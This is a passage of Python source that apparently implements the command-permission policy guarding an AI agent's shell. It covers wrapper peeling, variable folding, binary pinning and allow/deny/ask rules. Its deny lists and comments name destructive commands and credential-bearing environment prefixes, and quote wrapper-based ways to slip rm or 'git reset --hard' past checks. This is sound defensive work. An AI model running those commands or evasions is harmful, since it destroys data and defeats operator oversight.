        "PIPESTATUS", "DIRSTACK", "GROUPS", "HISTFILE", "HISTCMD", "EPOCHSECONDS",
        "EPOCHREALTIME", "GLOBIGNORE", "TIMEFORMAT", "INPUTRC", "TERMINFO",
    },
)
_ENV_SENSITIVE_PREFIXES: tuple[str, ...] = (
    "LD_", "DYLD_", "BASH", "GIT_", "PYTHON", "NODE_", "NPM_", "YARN_", "PIP_",
    "UV_", "CARGO_", "RUSTUP_", "DOCKER_", "KUBE", "AWS_", "AZURE_", "GOOGLE_",
    "GCLOUD_", "SSH_", "XDG_", "HTTP_", "HTTPS_", "FTP_", "ALL_PROXY", "NO_PROXY",
    "PS", "CURL_", "WGET", "LESS", "GCONV_", "MALLOC_", "SUDO_", "GNUPG", "GPG_",
)


def _sensitive_assignment_name(name: str) -> bool:
    n = (name or "").upper()
    return (
        n in _ENV_SENSITIVE_NAMES
        or n.startswith(_ENV_SENSITIVE_PREFIXES)
        or n.endswith("_PROXY")
    )


def _literal_assignment(word: str) -> bool:
    """``NAME=literal`` with a non-sensitive name (see ``_ENV_SENSITIVE_*``)."""
    m = _LITERAL_ASSIGN_RE.match(word)
    return bool(m) and not _sensitive_assignment_name(m.group(1))


def _raw_words(text: str) -> list[tuple[str, int]] | None:
    """Whitespace-split RAW words of ``text`` (quotes kept) with their start
    offsets; None on an unterminated quote."""
    words: list[tuple[str, int]] = []
    quote: str | None = None
    start = -1
    i, n = 0, len(text)
    while i < n:
        c = text[i]
        if quote is not None:
            if quote == '"' and c == "\\" and i + 1 < n:
                i += 2
                continue
            if c == quote:
                quote = None
            i += 1
            continue
        if c.isspace():
            if start >= 0:
                words.append((text[start:i], start))
                start = -1
            i += 1
            continue
        if start < 0:
            start = i
        if c in "'\"":
            quote = c
        elif c == "\\" and i + 1 < n:
            i += 2
            continue
        i += 1
    if quote is not None:
        return None
    if start >= 0:
        words.append((text[start:], start))
    return words


def _wrapper_operand_index(name: str, toks: list[str], i: int) -> int | None:
    """Index of the first operand word after wrapper ``toks[i]``, or None
    when the wrapper's own arguments are not EXACTLY understood."""
    j = i + 1
    n = len(toks)
    if name == "nohup":
        return j
    if name == "time":
        while j < n and toks[j] in ("-p", "--portability"):
            j += 1
        return j
    if name == "timeout":
        while j < n and toks[j].startswith("-"):
            t = toks[j]
            if t in ("-v", "--verbose", "--preserve-status", "--foreground"):
                j += 1
            elif t in ("-k", "-s", "--kill-after", "--signal"):
                if j + 1 >= n or not _TIMEOUT_VALUE_RE.match(toks[j + 1]):
                    return None
                j += 2
            elif t.startswith(("--kill-after=", "--signal=")):
                if not _TIMEOUT_VALUE_RE.match(t.split("=", 1)[1]):
                    return None
                j += 1
            elif len(t) > 2 and t[:2] in ("-k", "-s") and _TIMEOUT_VALUE_RE.match(t[2:]):
                j += 1
            else:
                return None
        if j >= n or not _TIMEOUT_DURATION_RE.match(toks[j]):
            return None
        return j + 1
    if name == "nice":
        if j < n and toks[j].startswith("-"):
            t = toks[j]
            if t in ("-n", "--adjustment"):
                if j + 1 >= n or not _NICE_ADJ_RE.match(toks[j + 1]):
                    return None
                return j + 2
            if t.startswith("--adjustment="):
                return j + 1 if _NICE_ADJ_RE.match(t.split("=", 1)[1]) else None
            if t.startswith("-n") and _NICE_ADJ_RE.match(t[2:]):
                return j + 1
            return None  # legacy `-N` and anything else: not stripped
        return j
    if name == "stdbuf":
        while j < n and toks[j].startswith("-"):
            t = toks[j]
            if t in ("-i", "-o", "-e"):
                if j + 1 >= n or not _STDBUF_MODE_RE.match(toks[j + 1]):
                    return None
                j += 2
            elif len(t) > 2 and t[:2] in ("-i", "-o", "-e") and _STDBUF_MODE_RE.match(t[2:]):
                j += 1
            elif t.startswith(("--input=", "--output=", "--error=")) and _STDBUF_MODE_RE.match(
                t.split("=", 1)[1]
            ):
                j += 1
            else:
                return None
        return j
    if name == "env":
        while j < n:
            t = toks[j]
            if t in ("-i", "--ignore-environment"):
                j += 1
            elif t.startswith("-"):
                return None  # -S / -u / -C / unknown: not stripped
            elif _ASSIGN_WORD_RE.match(t):
                if not _literal_assignment(t):
                    return None
                j += 1
            else:
                break
        return j
    return None


# ── wrapper identity (Argus blocks on edcb1f68 / 006492b93) ────────────────
#
# Peeling is OFF by default. The policy cannot see the execution shell's real
# PATH, functions, aliases or mounts, so a BARE wrapper name (`timeout`) may run
# a different binary than any the policy could check: it keeps today's
# decision (an ask). The one exception needs no command rewrite: the token is
# itself an ABSOLUTE path (nothing can shadow it), that exact path carries a
# configured path + sha256 allow pin that matches the file, the file is outside
# the workspace and the temp dir, and (POSIX) the file and every ancestor are
# root-owned and neither group- nor world-writable. On Windows the Git Bash
# mapping of `/usr/bin` cannot be proven from the policy process, so the
# exception never applies there. Binding a bare name by rewriting the command
# to the verified path is filed as .MEMORY/sessions/ubermega/
# DESIGN-wrapper-rewrite-bind.md.


def _wrapper_platform_is_windows() -> bool:
    import os
    import sys

    return sys.platform.startswith("win") or not hasattr(os, "getuid")


def _wrapper_is_file(path: str) -> bool:
    import os

    return os.path.isfile(path)


def _path_stat(path: str, follow: bool) -> tuple[int, int] | None:
    """``(uid, mode)`` of ``path`` (lstat when not ``follow``); None on error."""
    import os

    try:
        st = os.stat(path) if follow else os.lstat(path)
    except OSError:
        return None
    return st.st_uid, st.st_mode


def _path_write_trusted(path: str) -> bool | None:
    """True when ``path`` and every ancestor up to the filesystem root -- on
    both its lexical spelling (links included) and its resolved target -- are
    owned by uid 0 and neither group- nor world-writable; False when any is
    not; None when this platform cannot prove it (Windows ACLs)."""
    import os
    import stat

    if _wrapper_platform_is_windows():
        return None
    for start, follow in ((os.path.abspath(path), False), (os.path.realpath(path), True)):
        p = start
        while True:
            got = _path_stat(p, follow)
            if got is None:
                return False
            uid, mode = got
            if uid != 0 or mode & (stat.S_IWGRP | stat.S_IWOTH):
                return False
            parent = os.path.dirname(p)
            if parent == p:
                break
            p = parent
    return True


def _under(path: str, root: str) -> bool:
    import os

    try:
        p = os.path.normcase(os.path.realpath(path))
        r = os.path.normcase(os.path.realpath(root)).rstrip("\\/")
    except (OSError, ValueError):
        return False
    return p == r or p.startswith(r + os.sep)


def _wrapper_identity_ok(
    token: str, name: str, policy: dict[str, Any] | None, workspace_root: str | None
) -> bool:
    import posixpath
    import tempfile

    if _wrapper_platform_is_windows():
        return False
    if not token.startswith("/") or posixpath.basename(token) != name:
        return False  # bare names, relative paths: never (see block comment)
    _patterns, pinned_path, pinned_sha = _normalize_allow_entry(
        ((policy or {}).get("allow") or {}).get(name)
    )
    if not (pinned_path and pinned_sha):
        return False
    if posixpath.normpath(pinned_path) != posixpath.normpath(token):
        return False
    if not _wrapper_is_file(token):
        return False
    if workspace_root and _under(token, workspace_root):
        return False
    if _under(token, tempfile.gettempdir()):
        return False
    actual = _sha256_file(token)
    if actual is None or actual.lower() != pinned_sha.strip().lower():
        return False
    return _path_write_trusted(token) is True


def _wrapper_outer_allows(name: str, own_args: str, policy: dict[str, Any] | None) -> bool:
    """The wrapper's OWN rules allow it with ``own_args`` (everything after
    the wrapper token): no family ask/deny, no matching deny pattern, and an
    allow-entry pattern that matches. The pin is identity, never an allow."""
    pol = policy or {}
    if _configured_family_verdict(pol, name) in ("ask", "deny"):
        return False
    if resolve_family_verdict(pol, name) in ("ask", "deny"):
        return False
    deny_patterns, _p, _s = _normalize_allow_entry((pol.get("deny") or {}).get(name))
    if any(_pattern_matches(p, own_args) for p in deny_patterns):
        return False
    patterns, _p, _s = _normalize_allow_entry((pol.get("allow") or {}).get(name))
    return any(_pattern_matches(p, own_args) for p in patterns)


def _transparent_wrapper_inner(
    segment: str,
    policy: dict[str, Any] | None = None,
    workspace_root: str | None = None,
) -> str | None:
    """The command a chain of transparent wrappers runs, as its original
    text; None when ``segment`` is not such a wrapper or is not EXACTLY
    strippable (the caller then keeps the segment as it is)."""
    text = segment.strip()
    words = _raw_words(text)
    if not words:
        return None
    toks = [w for w, _ in words]
    i = 0
    peeled = False
    # Same depth bound as the neutral peeler: a deeper chain is left to the
    # existing fail-closed reading (file_tool.unclassified / locked floor).
    from .shell_wrapper_peel import PEEL_MAX_DEPTH

    for _ in range(PEEL_MAX_DEPTH + 1):
        if i >= len(toks):
            return None
        name = _normalize_basename(toks[i])
        if name not in _TRANSPARENT_WRAPPERS:
            break
        # Argus (edcb1f68): the OUTER program must be the system wrapper. A
        # path-spelled, PATH-shadowed, untrusted or pin-mismatched wrapper is
        # never peeled: the whole segment keeps today's reading.
        if not _wrapper_identity_ok(toks[i], name, policy, workspace_root):
            return None
        # Argus (e48ca2a9a): an explicit rule on the OUTER wrapper always
        # wins. Peeling only replaces "unlisted -> ask": the wrapper must be
        # ALLOWED by its own allow entry for its own arguments; a family
        # ask/deny or a matching deny pattern keeps the wrapper's decision.
        own_args = text[words[i + 1][1]:] if i + 1 < len(words) else ""
        if not _wrapper_outer_allows(name, own_args, policy):
            return None
        j = _wrapper_operand_index(name, toks, i)
        if j is None or any(not _PLAIN_TOKEN_RE.match(t) for t in toks[i:j]):
            return None
        peeled = True
        i = j
    else:
        return None
    if not peeled or i >= len(toks):
        return None
    head = toks[i]
    # An inner command word that is an expansion, quoted, or an assignment is
    # unanalysable here: keep the wrapper's own (asking) reading.
    if "$" in head or "`" in head or head[:1] in "'\"" or _ASSIGN_WORD_RE.match(head):
        return None
    return text[words[i][1]:]


def _unwrap_transparent_segments(
    segments: list[str],
    policy: dict[str, Any],
    grants: set[str],
    workspace_root: str | None = None,
) -> tuple[list[str], dict[str, Any] | None]:
    """Each segment with its transparent wrappers stripped, plus the first
    Phase 0/1 refusal an INNER command earns (OS mismatch, family deny,
    deny table -- with the same user-intent grant override as Phase 1)."""
    out: list[str] = []
    for seg in segments:
        inner = _transparent_wrapper_inner(seg, policy, workspace_root)
        if inner is None:
            out.append(seg)
            continue
        os_check = _evaluate_os_mismatch([inner])
        if os_check is not None:
            return out, os_check
        base, _args = _base_command(inner)
        if not (base in grants and base not in _JUDGE_DENYLIST):
            if resolve_family_verdict(policy, base) == "deny":
                return out, {
                    "allowed": False,
                    "reason": (
                        f"Command `{base}` denied by family policy (commands.{base} = deny)."
                    ),
                    "matched_rule": f"commands.{base}",
                }
            deny_result = _evaluate_segment_deny(inner, policy)
            if deny_result is not None:
                return out, deny_result
        out.append(inner)
    return out, None


# ── Fewer asks, change 2: literal shell variables ──────────────────────────
#
# `cd d && S=path && git commit -F $S/msg` asked: the bare `S=path` segment had
# no allow rule, and `$S` hid the real path from the path-aware rungs. A
# segment of ONLY `NAME=literal` assignments runs nothing and is allowed (see
# `_literal_assignment_segment`). A name assigned exactly once, by such a
# segment, at the head of a pure list item (first, or after `;` / newline /
# `&&` -- never after `||`, `|` or `&`, never piped or backgrounded), to a
# literal value, is folded into LATER ARGUMENT words before judging. A name
# assigned after `&&` is only valid until the next separator that is not `&&`.
# NEVER folded: the command word (a variable there keeps today's refusal),
# assignment values, single-quoted or escaped `$`, a reassigned / appended /
# prefix-assigned / sensitive name. Any grouping, keyword, substitution,
# heredoc, `${...}` beyond `${NAME}`, comment or variable-state builtin turns
# folding off. `_evaluate_bash_policy_decision` judges BOTH texts: a hard
# refusal of either wins, otherwise the folded verdict stands.
_FOLD_BLOCKERS_RE = re.compile(r"`|\$\(|<\(|>\(|<<|\$\{(?![A-Za-z_][A-Za-z0-9_]*\})")
_FOLD_REF_RE = re.compile(r"\$(?:\{([A-Za-z_][A-Za-z0-9_]*)\}|([A-Za-z_][A-Za-z0-9_]*))")
_APPEND_WORD_RE = re.compile(r"^([A-Za-z_][A-Za-z0-9_]*)\+=")
_FOLD_KEYWORDS: frozenset[str] = frozenset(
    {"if", "then", "else", "elif", "fi", "for", "while", "until", "do", "done", "case",
     "esac", "function", "select", "coproc", "!", "[[", "{", "}"},
)
_FOLD_VAR_STATE_BUILTINS: frozenset[str] = frozenset(
    {"eval", "source", ".", "export", "unset", "read", "declare", "typeset", "local",
     "readonly", "mapfile", "readarray", "getopts", "let", "alias", "trap", "shopt",
     "enable", "builtin", "command", "exec", "set"},
)


def _fold_split(command: str) -> list[tuple[str, str]] | None:
    """Top-level ``(segment_text, separator_after)`` pairs of ``command``;
    None on a grouping construct, an unterminated quote or a comment."""
    parts: list[tuple[str, str]] = []
    buf: list[str] = []
    quote: str | None = None
    i, n = 0, len(command)
    while i < n:
        c = command[i]
        if quote is not None:
            buf.append(c)
            if quote == '"' and c == "\\" and i + 1 < n:
                buf.append(command[i + 1])
                i += 2
                continue
            if c == quote:
                quote = None
            i += 1
            continue
        if c in "'\"":
            quote = c
            buf.append(c)
            i += 1
            continue
        if c == "\\" and i + 1 < n:
            buf += [c, command[i + 1]]
            i += 2
            continue
        if c == "$" and command[i + 1 : i + 2] == "{":
            close = command.find("}", i)
            if close < 0:
                return None
            buf.append(command[i : close + 1])
            i = close + 1
            continue
        if c in "(){}":
            return None
        if c == "#" and (not buf or buf[-1].isspace()):
            return None
        two = command[i : i + 2]
        if two in ("&&", "||", "|&"):
            parts.append(("".join(buf), two))
            buf = []
            i += 2
            continue
        if c in ";|&\n":
            # Redirection spellings (`2>&1`, `>&2`, `&>f`, `>|f`) are no separator.
            if c == "&" and ((buf and buf[-1] in "<>") or command[i + 1 : i + 2] == ">"):
                buf.append(c)
                i += 1
                continue
            if c == "|" and buf and buf[-1] == ">":
                buf.append(c)
                i += 1
                continue
            parts.append(("".join(buf), c))
            buf = []
            i += 1
            continue
        buf.append(c)
        i += 1
    if quote is not None:
        return None
    parts.append(("".join(buf), ""))
    return parts


def _fold_word(word: str, values: dict[str, str]) -> str:
    """``word`` with every foldable ``$NAME`` / ``${NAME}`` replaced; single
    quotes and backslash-escaped dollars are left alone."""
    out: list[str] = []
    quote: str | None = None
    i, n = 0, len(word)
    while i < n:
        c = word[i]
        if quote == "'":
            out.append(c)
            if c == "'":
                quote = None
            i += 1
            continue
        if c == "\\" and i + 1 < n:
            out += [c, word[i + 1]]
            i += 2
            continue
        if c == '"':
            quote = None if quote == '"' else '"'
            out.append(c)
            i += 1
            continue
        if c == "'" and quote is None:
            quote = "'"
            out.append(c)
            i += 1
            continue
        if c == "$":
            m = _FOLD_REF_RE.match(word, i)
            if m is not None and (m.group(1) or m.group(2)) in values:
                out.append(values[m.group(1) or m.group(2)])
                i = m.end()
                continue
        out.append(c)
        i += 1
    return "".join(out)


def _fold_literal_vars(command: str) -> str | None:
    """``command`` with proven-literal shell variables folded into later
    argument words, or None when nothing can be folded safely."""
    if not command or "$" not in command or "=" not in command:
        return None
    if _FOLD_BLOCKERS_RE.search(command):
        return None
    parts = _fold_split(command)
    if parts is None:
        return None
    values: dict[str, str] = {}
    conditional: set[str] = set()
    burnt: set[str] = set()
    list_pure, in_and, tracking = True, False, True
    out: list[str] = []

    def _burn(name: str) -> None:
        values.pop(name, None)
        conditional.discard(name)
        burnt.add(name)

    for text, sep in parts:
        words = _raw_words(text)
        if words is None:
            return None
        toks = [w for w, _ in words]
        new_text = text
        if toks:
            if toks[0] in _FOLD_KEYWORDS:
                return None
            k = 0
            while k < len(toks) and (_ASSIGN_WORD_RE.match(toks[k]) or _APPEND_WORD_RE.match(toks[k])):
                k += 1
            cmd = _normalize_basename(toks[k]) if k < len(toks) else ""
            if tracking and (
                cmd in _FOLD_VAR_STATE_BUILTINS
                or (cmd == "printf" and any(t.startswith("-v") for t in toks[k + 1 :]))
            ):
                tracking = False
                values.clear()
            if values and k + 1 < len(toks):
                pieces: list[str] = []
                pos = 0
                for w, start in words[k + 1 :]:
                    fw = _fold_word(w, values)
                    if fw != w:
                        pieces += [text[pos:start], fw]
                        pos = start + len(w)
                pieces.append(text[pos:])
                new_text = "".join(pieces)
            if tracking and k:
                record = k == len(toks) and list_pure and sep not in ("|", "|&", "&")
                for w in toks[:k]:
                    am = _ASSIGN_WORD_RE.match(w)
                    name = am.group(0)[:-1] if am else _APPEND_WORD_RE.match(w).group(1)
                    lit = _LITERAL_ASSIGN_RE.match(w)
                    if (
                        not record
                        or am is None
                        or lit is None
                        or name in values
                        or name in burnt
                        or _sensitive_assignment_name(name)
                    ):
                        _burn(name)
                        continue
                    values[name] = lit.group(2)
                    if in_and:
                        conditional.add(name)
        out.append(new_text + sep)
        if sep != "&&":
            for name in list(conditional):
                _burn(name)
        if sep in (";", "\n"):
            list_pure, in_and = True, False
        elif sep == "&&":
            in_and = True
        elif sep:
            list_pure = False
    folded = "".join(out)
    return folded if folded != command else None


def _literal_assignment_segment(segment: str) -> bool:
    """A segment of ONLY non-sensitive ``NAME=literal`` assignments: it sets
    shell variables and runs nothing."""
    words = _raw_words(segment.strip())
    # normalize_command_segments leaves the first `&` of a `&&` on the
    # segment before it (`S=x && y` -> `S=x &`, `y`); a backgrounded
    # assignment runs nothing either, so a trailing lone `&` is ignored.
    if words and words[-1][0] == "&":
        words = words[:-1]
    return bool(words) and all(_literal_assignment(w) for w, _ in words)


# `command -v|-V NAME...` (POSIX command(1)) LOOKS UP each name and prints how
# the shell would resolve it; it runs nothing -- read-only like `which` /
# `type`. Only that exact shape: one flag, then one or more plain names; a
# trailing null-sink / fd redirection or the `&` left by `&&` splitting is
# ignored. `command PROG args` (which RUNS PROG) and `command -p ...` are NOT
# this shape and keep their own judgement.
_COMMAND_LOOKUP_NAME_RE = re.compile(r"^[A-Za-z0-9_][A-Za-z0-9_.+-]*$")
_LOOKUP_TRAILER_RE = re.compile(r"^(?:(?:\d?>>?|&>)(?:/dev/null|nul|NUL)|\d?>&\d|&)$")


def _command_lookup_segment(segment: str) -> bool:
    toks = segment.split()
    while toks and _LOOKUP_TRAILER_RE.match(toks[-1]):
        toks = toks[:-1]
    return (
        len(toks) >= 3
        and toks[0] == "command"
        and toks[1] in ("-v", "-V")
        and all(_COMMAND_LOOKUP_NAME_RE.match(t) for t in toks[2:])
    )


def _pattern_matches(pattern: str, args: str) -> bool:
    """Match a policy pattern against a command's args text.

    "" pattern → only matches when args is empty (operator authorized
        the bare command, no args)
    "*" → matches anything (empty args included)
    "status" → exact match (no args)
    "status *" → status with any args
    "push --force*" → starts with "push --force"
    """
    pattern_clean = pattern.strip()
    if not pattern_clean:
        return not args
    if pattern_clean == "*":
        return True
    return fnmatch.fnmatchcase(args, pattern_clean)


# Denied filesystem-deletion commands -> point the agent at the governed tool.
# rm et al. stay DENIED; this only makes the refusal ACTIONABLE. ai_delete is the
# sanctioned single-file delete: it moves the file to .TRASH with a receipt
# (recoverable), and hard-deletes regenerable build/cache dirs.
_DELETE_COMMAND_HINTS: dict[str, str] = {
    "rm": " Use `ai_delete(path=...)` -- the governed single-file delete (to .TRASH, recoverable, with a receipt); regenerable build/cache dirs hard-delete. Raw rm stays denied.",
    "rmdir": " Use `ai_delete(path=...)`; regenerable dirs are hard-deleted by it. Raw rmdir stays denied.",
    "unlink": " Use `ai_delete(path=...)` -- governed, trash-with-receipt. Raw unlink stays denied.",
    "del": " Use `ai_delete(path=...)` -- governed, trash-with-receipt. Raw del stays denied.",
}


def _evaluate_segment_deny(segment: str, policy: dict[str, Any]) -> dict[str, Any] | None:
    """Deny-table check for one un-chained segment.

    Returns a block decision when a deny rule fires, or None when the
    segment passes the deny pass. An empty/unparseable segment is itself
    a block decision (we never silently allow something we couldn't
    tokenize).
    """
    base, args = _base_command(segment)
    if not base:
        return {
            "allowed": False,
            "reason": "Empty bash command segment.",
            "matched_rule": None,
        }

    deny_table = policy.get("deny") or {}
    for pattern in deny_table.get(base, []) or []:
        if _pattern_matches(pattern, args):
            reason = f"Command `{base} {args}` blocked by deny rule `{base}[{pattern}]`."
            reason += _DELETE_COMMAND_HINTS.get(base, "")
            return {
                "allowed": False,
                "reason": reason,
                "matched_rule": f"deny.{base}[{pattern}]",
            }
    toks = _segment_tokens(segment)
    if base == "git":
        hit = _git_deny_through_global_options(toks, deny_table.get("git", []) or [], segment)
        if hit is not None:
            return hit
    # #1135: a deny rule binds the WRAPPED command too. `env git reset
    # --hard` / `timeout 5 rm x` used to be judged as `env` / `timeout`.
    # `command -v rm` only LOOKS rm up: nothing is wrapped (same exemption
    # as _locked_family_through_wrappers).
    if _command_lookup_segment(segment):
        return None
    try:
        from .shell_wrapper_peel import basename_token, peel_wrapper_candidates

        wrapped = peel_wrapper_candidates(list(toks))[1:]
    except Exception:  # noqa: BLE001 - the first-word pass above still stands
        wrapped = []
    for cand in wrapped:
        if not cand:
            continue
        wbase = _normalize_basename(basename_token(cand[0]))
        if wbase == "git":
            hit = _git_deny_through_global_options(cand, deny_table.get("git", []) or [], segment)
            if hit is not None:
                return hit
        wargs = " ".join(cand[1:])
        for pattern in deny_table.get(wbase, []) or []:
            if _pattern_matches(pattern, wargs):
                return {
                    "allowed": False,
                    "reason": (
                        f"Command `{segment.strip()}` runs `{wbase} {wargs}` through a "
                        f"wrapper; blocked by deny rule `{wbase}[{pattern}]`."
                        + _DELETE_COMMAND_HINTS.get(wbase, "")
                    ),
                    "matched_rule": f"deny.{wbase}[{pattern}]",
                }
    return None


def _segment_tokens(segment: str) -> list[str]:
    import shlex

    try:
        toks = shlex.split(segment, posix=True)
    except ValueError:
        toks = segment.split()
    while toks and _ENV_PREFIX_RE.match(toks[0] + " "):
        toks = toks[1:]
    return toks


def _git_deny_through_global_options(
    toks: list[str], patterns: list[str], segment: str
) -> dict[str, Any] | None:
    """#1135: the git deny table matched the RAW argument tail, so
    `git -C repo reset --hard`, `git push origin main --force` and
    `git clean -xdf` all slipped past `reset --hard*` / `push --force*` /
    `clean -fd*`. The shape is now read with git's global options parsed and
    the subcommand's flags in any order (the host destructive floor's git
    grammar), and the operator's deny rule for that SUBCOMMAND applies."""
    try:
        from .host_destructive_floor import git_destructive_shape

        shape = git_destructive_shape(toks)
    except Exception:  # noqa: BLE001 - the raw-tail match still stands
        return None
    if shape is None:
        return None
    what, sub = shape
    for pattern in patterns:
        if pattern.split(maxsplit=1)[:1] == [sub]:
            return {
                "allowed": False,
                "reason": (
                    f"Command `{segment.strip()}` is `{what}` once git's global options "
                    f"and flag order are normalised; blocked by deny rule `git[{pattern}]`."
                ),
                "matched_rule": f"deny.git[{pattern}]",
            }
    return None


# ── #100 FIX2: resolved-binary verification (PATH-spoofing defense) ──────────
#
# An allow entry MAY be a legacy list of patterns (`["status", "push *"]`) OR a
# dict that ALSO pins the trusted binary:
#
#     {"patterns": ["status"], "path": "/usr/bin/git", "sha256": "<hex>"}
#
# When a path (and/or sha256) is pinned, the RESOLVED binary (what PATH would
# actually execute) must equal the pin before the command is allowed — otherwise
# an attacker who controls PATH could run a hostile `git` under the allowlisted
# name. Legacy list-shape entries pin nothing and are byte-identical to before.
# `_which` / `_samepath` / `_sha256_file` are module-level indirections so the
# policy stays a pure evaluator that tests can drive hermetically.


def _which(name: str) -> str | None:
    import shutil

    return shutil.which(name)


def _samepath(a: str, b: str) -> bool:
    import os

    try:
        return os.path.normcase(os.path.realpath(a)) == os.path.normcase(os.path.realpath(b))
    except OSError:
        return False


def _sha256_file(path: str) -> str | None:
    import hashlib

    try:
        h = hashlib.sha256()
        with open(path, "rb") as fh:
            for chunk in iter(lambda: fh.read(65536), b""):
                h.update(chunk)
        return h.hexdigest()
    except OSError:
        return None


def _normalize_allow_entry(entry: Any) -> tuple[list[str], str | None, str | None]:
    """Split a legacy list OR dict-shape allow entry into
    (patterns, pinned_path, pinned_sha256). Unknown shapes yield no patterns
    (fail closed — the segment falls through to the default policy)."""
    if isinstance(entry, dict):
        patterns = [str(p) for p in (entry.get("patterns") or [])]
        path = entry.get("path")
        sha = entry.get("sha256")
        return (patterns, str(path) if path else None, str(sha) if sha else None)
    if isinstance(entry, (list, tuple)):
        return ([str(p) for p in entry], None, None)
    return ([], None, None)


def _verify_resolved_binary(
    base: str, pinned_path: str | None, pinned_sha: str | None
) -> dict[str, Any] | None:
    """Return a BLOCK decision when the resolved binary fails to match the pin,
    or None when it matches (or nothing is pinned). matched_rule
    `allow.<base>.path_mismatch` lets the caller emit a distinct
    `bash_policy_path_mismatch` audit event."""
    if not pinned_path and not pinned_sha:
        return None  # legacy / unpinned → no resolution, no behavior change

    def _block(reason: str) -> dict[str, Any]:
        return {
            "allowed": False,
            "reason": reason,
            "matched_rule": f"allow.{base}.path_mismatch",
        }

    resolved = _which(base)
    if resolved is None:
        return _block(
            f"Command `{base}` is allowlisted with a pinned trusted binary "
            f"(`{pinned_path or 'sha256'}`), but `{base}` is not found on PATH — "
            "cannot verify the binary that would execute. Refusing (fail closed)."
        )
    if pinned_path and not _samepath(resolved, pinned_path):
        return _block(
            f"Command `{base}` resolves to `{resolved}` but the policy pins "
            f"`{pinned_path}` — possible PATH spoofing. Refused."
        )
    if pinned_sha:
        actual = _sha256_file(resolved)
        if actual is None:
            return _block(
                f"Command `{base}` at `{resolved}` could not be hashed for the "
                "pinned-sha256 integrity check. Refusing (fail closed)."
            )
        if actual.lower() != pinned_sha.strip().lower():
            return _block(
                f"Command `{base}` at `{resolved}` has sha256 {actual[:12]}… which "
                f"≠ the pinned {pinned_sha.strip()[:12]}… — the binary was substituted "
                "or tampered. Refused."
            )
    return None


# ── #472: ask-ineligible families ────────────────────────────────────
#
# default="ask" escalates UNLISTED commands to a one-shot operator
# confirmation. File-mutation primitives must NOT ride that escalation:
# they are the Windows/PowerShell analogs of the rm/del family (which the
# _JUDGE_DENYLIST / deny-table already hard-refuse), and an ask here would
# put "delete infrastructure file" one operator click away. These stay on
# the hard default-block backstop; an operator who wants them types an
# explicit allow rule. This set can only ADD refusals relative to
# default=block — it can never authorize anything.
_ASK_INELIGIBLE_FAMILIES: frozenset[str] = frozenset(
    {
        # deletion (POSIX names already locked/denied elsewhere; belt)
        "rm", "rmdir", "del", "erase", "unlink", "rd",
        # PowerShell file-mutation cmdlets + canonical aliases
        "remove-item", "ri",
        "move-item", "mi",
        "copy-item", "cpi",
        "rename-item", "rni",
        "new-item", "ni",
        "out-file",
        "set-content", "sc",
        "add-content", "ac",
        "clear-content", "clc",
        # disk/link-level mutations
        "format", "mklink",
    },
)


# #865: the test builtin — `[ … ]`, `[[ … ]]`, `test …` — is a pure
# read-only predicate; its flags (-e/-x/-f…) are ARGUMENTS. It evaluates,
# mutates nothing, and dangerous payloads near it (substitution, chains,
# locked families in other segments) are refused by the earlier
# full-command phases, which run before this per-segment allow check.
_TEST_BUILTIN_BASES: frozenset[str] = frozenset({"[", "[[", "test"})


def _evaluate_segment_allow(segment: str, policy: dict[str, Any]) -> dict[str, Any]:
    """Allow-table + default check for one un-chained segment.

    Caller must have already passed the segment through the deny pass
    and the dangerous-chain pass.
    """
    base, args = _base_command(segment)
    if not base:
        return {
            "allowed": False,
            "reason": "Empty bash command segment.",
            "matched_rule": None,
        }

    if base in _TEST_BUILTIN_BASES:
        return {
            "allowed": True,
            "reason": "test builtin — read-only predicate.",
            "matched_rule": "builtin.test",
        }

    allow_table = policy.get("allow") or {}
    default = str(policy.get("default") or "block").lower()

    patterns, pinned_path, pinned_sha = _normalize_allow_entry(allow_table.get(base))
    for pattern in patterns:
        if _pattern_matches(pattern, args):
            # #100 FIX2: when the entry pins a trusted binary, verify the
            # RESOLVED binary before allowing — a pattern match on the NAME is
            # not authority to run a spoofed binary of the same name.
            mismatch = _verify_resolved_binary(base, pinned_path, pinned_sha)
            if mismatch is not None:
                return mismatch
            return {
                "allowed": True,
                "reason": f"Allowed by allow.{base}[{pattern}].",
                "matched_rule": f"allow.{base}[{pattern}]",
            }

    if default == "allow":
        return {
            "allowed": True,
            "reason": "Allowed by default policy (default=allow).",
            "matched_rule": "default.allow",
        }

    if default == "ask":
        # #472 usability: an unlisted command escalates to the operator
        # instead of hard-blocking. Same one-shot ask contract as the
        # family verdict (#18): allowed=False + verdict="ask", mapped by
        # the hook layer to permissionDecision=ask; NEVER sticky. The
        # caller (_evaluate_bash_policy_decision) pins locked families to
        # a hard refusal so this can never escalate rm/sudo/dd to ask.
        # Expansion / indirection in the COMMAND position (`$SHELL -c …`,
        # `$0 …`, backtick) is unprovable — we cannot know what binary will
        # run, so it must NEVER be one operator click from execution. Pin it
        # to the hard backstop. (`$`/backtick were already refused inside the
        # dev-toolchain family; this covers the default=ask escalation path.)
        raw_first = segment.strip().split(maxsplit=1)[0] if segment.strip() else ""
        if base in _ASK_INELIGIBLE_FAMILIES or "$" in raw_first or "`" in raw_first:
            return {
                "allowed": False,
                "reason": (
                    f"Command `{base or raw_first}` blocked by default policy "
                    "(file-mutation primitives and command-position expansions "
                    "are not ask-eligible; no allow rule matched)."
                ),
                "matched_rule": "default.block",
            }
        return {
            "allowed": False,
            "verdict": "ask",
            "reason": (
                f"Command `{base}` requires operator confirmation "
                "(no allow rule matched; default=ask)."
            ),
            "matched_rule": "default.ask",
        }

    return {
        "allowed": False,
        "reason": (
            f"Command `{base}` blocked by default policy (default=block, no allow rule matched)."
        ),
        "matched_rule": "default.block",
    }


# ── THE redirect-target rule (#1310) ───────────────────────────────────────
# One documented rule, one home: redirect_target_rule (sink / unbounded /
# rooted / workspace). This floor, the parse-tree oracle and the judge's
# write attribution all classify through it, so they cannot disagree.
from .redirect_target_rule import (  # noqa: E402
    REDIRECT_TARGET_RULE,
    classify_redirect_target,
    redirect_target_words,
)


def _evaluate_redirect_target(
    surface: str, shell: str = "unknown", *, refuse_unbounded: bool = True
) -> dict[str, Any] | None:
    """Apply THE redirect-target rule (#1310) to every unquoted output
    redirect, as ``shell`` would read it. Returns a block decision or None.
    See the Phase 2c2 comment.

    ``refuse_unbounded`` is False only on the ORIGINAL pass when a folded
    pass follows: a target that literal folding resolves is then judged by
    its resolved value, and one it cannot resolve is refused there.

    Honours shell quoting (2026-10-30): a `>` inside a single- or
    double-quoted word is data, not a redirect (`sed 's/^/>> /'`). The
    target word is read with quote removal, so `> '/etc/x'` is still caught.
    """
